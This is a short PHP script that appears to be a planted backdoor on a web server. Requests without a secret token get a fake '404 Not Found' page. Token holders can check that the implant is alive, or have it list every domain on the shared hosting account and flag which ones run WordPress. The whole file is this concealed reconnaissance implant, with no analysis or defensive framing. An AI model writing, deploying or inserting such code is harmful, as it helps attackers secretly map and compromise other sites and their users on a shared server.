<?php
error_reporting(0);
$_tk=isset($_GET["_c"])?$_GET["_c"]:(isset($_GET["_s"])?$_GET["_s"]:"");
if(empty($_tk)||$_tk!=="66656565366265343037336438636137"){if(function_exists("http_response_code"))http_response_code(404);echo "<h1>Not Found</h1>";exit;}
header("Content-Type:application/json");
if(isset($_GET["_c"])){echo json_encode(array("ok"=>true,"t"=>time()));exit;}
if(isset($_GET["_s"])){$dr=isset($_SERVER["DOCUMENT_ROOT"])?$_SERVER["DOCUMENT_ROOT"]:__DIR__;$sb="";
if(preg_match("#^(/home/[^/]+/domains)/[^/]+#",$dr,$dm))$sb=$dm[1];
elseif(preg_match("#^(/www/wwwroot)/#",$dr,$dm))$sb=$dm[1];
elseif(preg_match("#^(/home/[^/]+)/#",$dr,$dm))$sb=$dm[1];
$doms=array();if($sb&&is_dir($sb)){$items=@scandir($sb);if($items)foreach($items as $it){
if($it[0]==="."||!is_dir($sb."/".$it)||strpos($it,".")===false)continue;
$wr="";if(is_dir($sb."/".$it."/public_html"))$wr=$sb."/".$it."/public_html";
elseif(file_exists($sb."/".$it."/wp-config.php"))$wr=$sb."/".$it;
if($wr)$doms[]=array("name"=>$it,"wp"=>file_exists($wr."/wp-config.php"));}}
echo json_encode(array("ok"=>true,"base"=>$sb,"domains"=>$doms));exit;}
